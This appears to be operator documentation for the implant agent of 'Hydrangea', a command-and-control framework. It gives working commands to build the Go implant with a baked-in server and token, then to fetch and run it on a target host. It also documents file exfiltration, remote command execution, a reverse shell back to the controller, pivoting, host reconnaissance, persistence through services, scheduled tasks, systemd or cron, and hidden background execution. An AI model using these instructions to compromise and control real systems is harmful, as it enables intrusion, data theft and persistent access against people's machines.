# Agents

The Hydrangea agent is a statically compiled Go binary. It dials the server on an agent port, registers with a `client_id` and auth token, then waits in a loop for orders. On disconnect it reconnects automatically with jitter.

---

## Building

### From the controller REPL (recommended)

The REPL's `build-client` command compiles the agent and embeds all server parameters at build time. No manual Go invocation is needed.

```
# Linux and Windows amd64, plain TCP
hydrangea ❯  build-client \
  --server-host 10.0.0.1 --server-port 9001 \
  --build-auth-token beacon-secret \
  --out ./dist

# Linux and Windows amd64, TLS with cert pinning
hydrangea ❯  build-client \
  --server-host 10.0.0.1 --server-port 9001 \
  --build-auth-token beacon-secret \
  --build-tls --build-tls-fingerprint AA:BB:CC:... \
  --out ./dist

# ARM64 Linux only
hydrangea ❯  build-client \
  --server-host 10.0.0.1 --server-port 9001 \
  --build-auth-token beacon-secret \
  --os linux --arch arm64 --out ./dist
```

Output files are named `hydrangea-client-<os>-<arch>[.exe]` in the `--out` directory. The builder sets `CGO_ENABLED=0` and `-trimpath` for fully static, reproducible binaries.

### Manual build with Go

```bash
cd client/go

# Current OS/arch, plain TCP
CGO_ENABLED=0 go build -trimpath \
  -ldflags "-s -w \
    -X 'main.DefaultServerHost=10.0.0.1' \
    -X 'main.DefaultServerPort=9001' \
    -X 'main.DefaultAuthToken=beacon-secret' \
    -X 'main.DefaultClientID=' \
    -X 'main.DefaultRootBase=.'" \
  -o hydrangea-client .

# Linux amd64, TLS with fingerprint pinning
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath \
  -ldflags "-s -w \
    -X 'main.DefaultServerHost=10.0.0.1' \
    -X 'main.DefaultServerPort=9001' \
    -X 'main.DefaultAuthToken=beacon-secret' \
    -X 'main.DefaultClientID=' \
    -X 'main.DefaultTLSEnabled=true' \
    -X 'main.DefaultTLSFingerprint=aabbcc...'" \
  -o hydrangea-client-linux-amd64 .

# Windows amd64 (note: backslashes must be escaped in ldflags)
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath \
  -ldflags "-s -w \
    -X main.DefaultServerHost=10.0.0.1 \
    -X main.DefaultServerPort=9001 \
    -X main.DefaultAuthToken=beacon-secret \
    -X 'main.DefaultRootBase=C:\\Hydrangea'" \
  -o hydrangea-client-windows-amd64.exe .
```

### Embedded defaults reference

| Variable | Description |
|---|---|
| `DefaultServerHost` | Server IP or hostname |
| `DefaultServerPort` | Agent port to connect to |
| `DefaultAuthToken` | Auth token for agent registration |
| `DefaultClientID` | Agent identifier (falls back to machine hostname if empty) |
| `DefaultRootBase` | Base directory for relative path resolution |
| `DefaultTLSEnabled` | `"true"` to enable TLS |
| `DefaultTLSFingerprint` | Server cert SHA-256 (implies TLS if non-empty) |

All of these can be overridden at runtime with the corresponding CLI flags.

---

## Deploying

After building, serve the binary from the controller and fetch it on target:

```
hydrangea ❯  serve-files --path ./dist
✓ File server started  (serving /home/op/dist)
  http://10.0.0.1:8888/
```

```bash
# Linux target
curl http://10.0.0.1:8888/hydrangea-client-linux-amd64 -o /tmp/agent
chmod +x /tmp/agent
/tmp/agent

# Windows target (PowerShell)
Invoke-WebRequest http://10.0.0.1:8888/hydrangea-client-windows-amd64.exe -OutFile agent.exe
.\agent.exe
```

If TLS and fingerprint were baked in at build time, no runtime flags are needed — the binary connects and registers immediately.

---

## Running

```bash
# Use all baked-in defaults
./hydrangea-client

# Override specific parameters
./hydrangea-client \
  --server 10.0.0.1 --port 9001 \
  --auth-token beacon-secret --client-id target-1

# TLS with cert pinning (can also be baked in)
./hydrangea-client --tls --tls-fingerprint AA:BB:CC:...
```

On startup the agent:
1. Parses flags (runtime flags override embedded defaults)
2. Falls back to the machine hostname as `client_id` if `DefaultClientID` is empty
3. Dials `server:port` over plain TCP or TLS
4. Sends a `REGISTER` frame with `client_id` and `token`
5. Waits for `REGISTERED` from the server, then enters the order loop

On disconnect it reconnects: 1–2 s jitter on clean close, 2–5 s on error.

---

## Orders

### PING

Keepalive from the server. The agent replies with `PONG`, echoing the `req_id` if present. The server uses this to measure round-trip time when `ping` is issued from the controller.

---

### LIST_DIR

List a directory and return a JSON array of entries.

```json
[
  {"name": "passwd", "is_dir": false, "bytes": 2783, "mtime": 1714000000},
  {"name": "hosts",  "is_dir": false, "bytes": 221,  "mtime": 1710000000}
]
```

---

### PULL_FILE

Read a file and send its contents back to the server as a `FILE` frame. The header includes a `sha256` field for integrity verification. The server writes the file to disk — either at the absolute path given by `save_as`, or under `server_storage/<client_id>/` if `save_as` is relative.

---

### PUSH_FILE

Receive a file sent by the server and write it to disk on the agent host. Parent directories are created automatically if they don't exist.

---

### EXEC

Execute a command and return `rc`, `stdout`, and `stderr`.

Two modes:

- **Shell mode** (`shell=true`): runs via `cmd.exe /C` on Windows or `/bin/sh -lc` on Unix. Supports pipes, redirects, and shell built-ins.
- **Direct mode** (`shell=false`): `cmd` can be a plain string (split by a quote-aware tokenizer) or a JSON array (e.g. `["ls", "-la", "/tmp"]`). The JSON array form is preferred when arguments contain spaces.

`rc = -1` means the process timed out or failed to start; `stderr` will contain the reason.

An optional `cwd` field sets the working directory, resolved through the path policy.

---

### SESSION_INFO

Return metadata about the agent host and process:

| Field | Description |
|---|---|
| `platform` | `windows` or `linux` |
| `system` | Full OS name |
| `version` | Go runtime version |
| `machine` | CPU architecture |
| `pid` | Agent process ID |
| `user` | Username running the agent |
| `hostname` | Machine hostname |
| `cwd` | Agent current working directory |
| `root` | Agent root base path |
| `executable` | Path to the agent binary |

The server also fires a `SESSION_INFO` request automatically 500 ms after an agent registers, populating the `user` and `hostname` columns in `clients` output without requiring a manual `session` command.

---

### REVERSE_SHELL

Dial `controller_addr` (`host:port`) and spawn an interactive shell with its I/O bound to the socket. The shell runs in a background goroutine so the C2 connection remains alive.

- **Unix:** `/bin/sh -i` with `Setsid` (new session, no controlling tty)
- **Windows:** `cmd.exe` with `CREATE_NEW_PROCESS_GROUP`

> Start your listener **before** issuing the command. The agent dials immediately.

---

### PORT_FORWARD

Launch a previously uploaded Ligolo agent binary in the background. The `filename` is resolved against the agent root. On Unix the binary is made executable automatically before launch. The process is released and runs independently — the agent loop continues uninterrupted.

The binary must already be present on the agent (sent via `push` or `port-forward` from the controller, which does both steps internally).

---

## Path Resolution

| Path type | Behavior |
|---|---|
| Absolute (`/etc/hosts`, `C:\Windows\...`) | Used verbatim |
| Relative | Joined to the agent's root base |
| Relative escaping root via `..` | Rejected with an error |

The root base is set by `DefaultRootBase` at build time and can be overridden with `--root` at runtime.

---

## TLS

The agent supports TLS with SHA-256 certificate fingerprint pinning. No CA chain is validated — trust is established solely by the SHA-256 digest of the server's leaf certificate DER encoding. This means self-signed certificates work without any extra setup on the agent side.

```bash
# With runtime flags
./hydrangea-client --tls --tls-fingerprint AA:BB:CC:...

# With baked-in TLS (no flags needed at runtime)
./hydrangea-client
```

Both plain hex (`aabbcc…`) and colon-separated (`AA:BB:CC:…`) fingerprint formats are accepted.

---

## Utility Modes

### `--debug`

Print the current configuration derived from baked-in defaults and runtime flags, then exit. Useful to verify what was embedded at build time.

```bash
$ ./hydrangea-client --debug
Server: 10.0.0.1
Port: 9001
Auth Token: beacon-secret
Client ID: default-hydrangea-beacon
Root: .
TLS: true
TLS Fingerprint: aabbcc...
```

---

### `--device-info`

Gather detailed system information about the current host and exit. Useful for rapid reconnaissance after deploying a beacon.

Collected fields on all platforms:
- Hostname, OS, architecture, Go version
- User (UID, username, home directory)
- PID, executable path, cwd
- Non-loopback network interfaces (name, MAC, IPv4, IPv6)

Additional fields on **Linux**:
- Root check, distro name and version (`/etc/os-release`)
- Kernel version (`uname -r`)
- CPU model and count (`/proc/cpuinfo`)
- Total and free memory (`/proc/meminfo`)
- Logged-in users (`who`)

Additional fields on **Windows**:
- Admin privilege check
- Windows version (`ver`)
- Logged-in users (`query user`)

---

### `--test-connection`

Perform a single `REGISTER` handshake and exit. The server acknowledges the connection using a temporary `test-connection-<N>` client ID without creating a persistent session. Exit code is `0` on success, `1` on failure.

```bash
# Test baked-in parameters
./hydrangea-client --test-connection

# Test with overrides
./hydrangea-client --server 10.0.0.1 --port 9001 --auth-token secret --test-connection
```

---

### `--persist`

Install system persistence for the agent and exit. The persistence entry embeds the current connection parameters (including TLS configuration). Requires elevated privileges.

| Platform | Method 1 (preferred) | Method 2 (fallback) |
|---|---|---|
| Windows | Windows Service (`sc.exe`, `start= auto`) | Scheduled Task (`schtasks /SC ONSTART`) |
| Linux | systemd unit (`/etc/systemd/system/`) | cron `@reboot` entry |

```bash
./hydrangea-client --persist
./hydrangea-client --server 10.0.0.1 --auth-token newtoken --tls --persist
```

---

## Background Execution

### Unix

```bash
# Detached with log redirect
nohup ./hydrangea-client > /tmp/.hyd.log 2>&1 &
disown

# New session (survives terminal close)
setsid -f ./hydrangea-client > /tmp/.hyd.log 2>&1

# Verify
pgrep -fl hydrangea-client

# Stop
pkill -f hydrangea-client
```

### Windows (CMD)

```cmd
start "" /min "C:\path\hydrangea-client-windows-amd64.exe"

REM Verify
tasklist | findstr /i hydrangea

REM Stop
taskkill /IM hydrangea-client-windows-amd64.exe /F
```

### Windows (PowerShell)

```powershell
Start-Process "C:\path\hydrangea-client-windows-amd64.exe" -WindowStyle Hidden
```

---

## Troubleshooting

**Registration failed / `auth_failed`**
Verify the agent token matches a token accepted on the target agent port. Check with `server-config` from the controller to confirm which tokens are configured for that port.

**TLS fingerprint mismatch**
Copy the fingerprint exactly from the server startup banner. Both `AA:BB:…` and `aabb…` formats are accepted.

**TLS agent connecting to plain-TCP server**
The server must also be started with TLS enabled. A TLS client cannot connect to a plain TCP server.

**EXEC quoting issues on non-shell mode**
Use a JSON array (`'["cmd","arg with spaces"]'`) rather than a plain string when arguments contain spaces. Shell mode handles quoting natively but requires `/bin/sh` or `cmd.exe` to be accessible.

**Windows backslash paths in ldflags**
Escape backslashes in `-ldflags`: `C:\\Hydrangea`, not `C:\Hydrangea`.

**Port-forward: binary not found**
The Ligolo agent must land under the agent's root directory. The `port-forward` command in the controller pushes the binary automatically before issuing the launch order.
